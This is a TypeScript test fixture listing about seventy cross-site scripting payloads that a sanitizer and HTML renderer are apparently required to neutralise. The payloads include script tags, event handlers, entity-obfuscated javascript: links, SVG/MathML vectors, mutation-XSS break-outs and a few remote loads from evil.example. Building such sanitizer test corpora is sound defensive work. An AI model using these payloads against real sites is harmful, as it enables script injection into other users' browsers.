// Malicious inline HTML (PLAN M2 §5, M2-2 Done): OWASP XSS Filter Evasion Cheat Sheet, SVG/MathML, `javascript:`
// hidden in character references, mutation XSS through <noscript>, <template>, comments and parser differentials,
// plus the area-link and link attributes this package allows. Every sample must come out of the sanitizer and the
// renderer without a script element, an event handler, a style attribute or a URL outside http/https/mailto/relative.
export interface XssSample {
  name: string;
  html: string;
}

export const XSS_CORPUS: readonly XssSample[] = [
  // Plain script and event handlers
  { name: 'script tag', html: '<script>alert(1)</script>' },
  { name: 'script with src', html: '<script src=https://evil.example/x.js></script>' },
  { name: 'uppercase script', html: '<SCRIPT>alert(1)</SCRIPT>' },
  { name: 'script split by null', html: '<scr\u0000ipt>alert(1)</scr\u0000ipt>' },
  { name: 'unclosed script', html: 'text<script>alert(1)' },
  { name: 'img onerror', html: '<img src=x onerror=alert(1)>' },
  { name: 'img onerror with slash separator', html: '<img/src=x/onerror=alert(1)>' },
  { name: 'body onload', html: '<body onload=alert(1)>' },
  { name: 'b onmouseover', html: '<b onmouseover="alert(1)">hover</b>' },
  { name: 'a onclick', html: '<a href="https://example.org" onclick="alert(1)">x</a>' },
  {
    name: 'mark with handler',
    html: '<mark class="texture-link" data-model-id="m1" data-texture-id="t1" data-color="#ff0000" onfocus="alert(1)" autofocus>x</mark>',
  },
  { name: 'handler without quotes and with tab', html: '<i\tonpointerenter=alert(1)>i</i>' },
  { name: 'details ontoggle', html: '<details open ontoggle=alert(1)>x</details>' },
  { name: 'input autofocus onfocus', html: '<input autofocus onfocus=alert(1)>' },
  { name: 'video source onerror', html: '<video><source onerror="alert(1)"></video>' },
  { name: 'iframe srcdoc', html: '<iframe srcdoc="<script>alert(1)</script>"></iframe>' },
  { name: 'object data', html: '<object data="javascript:alert(1)"></object>' },
  { name: 'embed src', html: '<embed src="javascript:alert(1)">' },
  { name: 'form action', html: '<form action="javascript:alert(1)"><button>go</button></form>' },
  { name: 'meta refresh', html: '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">' },
  { name: 'base href', html: '<base href="javascript:alert(1)//">' },
  { name: 'link import', html: '<link rel="import" href="https://evil.example/x.html">' },

  // URL schemes in links
  { name: 'javascript href', html: '<a href="javascript:alert(1)">x</a>' },
  { name: 'javascript href mixed case', html: '<a href="JaVaScRiPt:alert(1)">x</a>' },
  { name: 'javascript href leading space', html: '<a href="  javascript:alert(1)">x</a>' },
  { name: 'javascript href with tab', html: '<a href="jav\tascript:alert(1)">x</a>' },
  { name: 'javascript href with newline entity', html: '<a href="jav&#x0A;ascript:alert(1)">x</a>' },
  { name: 'javascript href with tab entity', html: '<a href="java&Tab;script:alert(1)">x</a>' },
  {
    name: 'javascript href decimal entities',
    html: '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
  },
  {
    name: 'javascript href hex entities without semicolons',
    html: '<a href="&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A;alert(1)">x</a>',
  },
  {
    name: 'javascript href padded decimal entities',
    html: '<a href="&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058alert(1)">x</a>',
  },
  { name: 'javascript href colon entity', html: '<a href="javascript&colon;alert(1)">x</a>' },
  { name: 'javascript href unquoted', html: '<a href=javascript:alert(1)>x</a>' },
  { name: 'javascript href single quotes', html: "<a href='javascript:alert(1)'>x</a>" },
  { name: 'vbscript href', html: '<a href="vbscript:msgbox(1)">x</a>' },
  { name: 'data html href', html: '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>' },
  { name: 'data href with entities', html: '<a href="&#100;ata:text/html,<script>alert(1)</script>">x</a>' },
  { name: 'duplicate href attribute', html: '<a href="https://example.org" href="javascript:alert(1)">x</a>' },
  { name: 'href in other attribute name', html: '<a xlink:href="javascript:alert(1)">x</a>' },
  {
    name: 'javascript in area link attributes',
    html: '<mark class="texture-link" data-model-id="javascript:alert(1)" data-texture-id="t" data-color="#fff">x</mark>',
  },
  {
    name: 'legacy area link with javascript href',
    html: '<a href="javascript:alert(1)" data-model-id="m" data-texture-id="t" data-hex-color="#00ff00">x</a>',
  },

  // Style and CSS
  { name: 'style attribute', html: '<b style="background:url(javascript:alert(1))">x</b>' },
  { name: 'style expression', html: '<i style="width: expression(alert(1))">x</i>' },
  { name: 'style element', html: '<style>@import "https://evil.example/x.css";</style>text' },
  { name: 'class and id clobbering', html: '<b id="__proto__" class="texture-link" name="location">x</b>' },

  // SVG and MathML
  { name: 'svg onload', html: '<svg onload=alert(1)>' },
  { name: 'svg script', html: '<svg><script>alert(1)</script></svg>' },
  {
    name: 'svg animate href',
    html: '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>x</text></a></svg>',
  },
  { name: 'svg use data', html: '<svg><use href="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=#x"></use></svg>' },
  { name: 'svg foreignObject', html: '<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>' },
  { name: 'math href', html: '<math><mtext><a href="javascript:alert(1)">x</a></mtext></math>' },
  { name: 'math mglyph style', html: '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>' },

  // Mutation XSS and parser differentials
  { name: 'noscript title break-out', html: '<noscript><p title="</noscript><img src=x onerror=alert(1)>">' },
  {
    name: 'noscript style break-out',
    html: '<noscript><style></noscript><img src=x onerror=alert(1)></style></noscript>',
  },
  { name: 'template content', html: '<template><img src=x onerror=alert(1)></template>' },
  { name: 'textarea break-out', html: '<textarea></textarea><img src=x onerror=alert(1)>' },
  { name: 'title break-out', html: '<title><img src=x onerror=alert(1)></title>' },
  { name: 'comment break-out', html: '<!--><img src=x onerror=alert(1)>-->' },
  { name: 'conditional comment', html: '<!--[if gte IE 4]><script>alert(1)</script><![endif]-->' },
  { name: 'cdata', html: '<![CDATA[<img src=x onerror=alert(1)>]]>' },
  { name: 'unterminated tag', html: '<b>bold<img src=x onerror=alert(1)' },
  { name: 'attribute with unterminated quote', html: '<a href="https://example.org>x</a><img src=x onerror=alert(1)>' },
  { name: 'escaped tags in text stay text', html: '&lt;script&gt;alert(1)&lt;/script&gt;' },
  { name: 'double escaped', html: '&amp;lt;img src=x onerror=alert(1)&amp;gt;' },
  { name: 'nested quotes in attribute', html: "<b title='\"><img src=x onerror=alert(1)>'>x</b>" },
  { name: 'tag with slash name', html: '<img/onerror=alert(1)//src=x>' },
  { name: 'xmp break-out', html: '<xmp></xmp><img src=x onerror=alert(1)>' },
  { name: 'plaintext', html: 'a<plaintext><img src=x onerror=alert(1)>' },
  { name: 'deep nesting', html: `${'<b><i>'.repeat(40)}x${'</i></b>'.repeat(40)}` },
  { name: 'link inside link', html: '<a href="https://example.org"><a href="javascript:alert(1)">x</a></a>' },
];
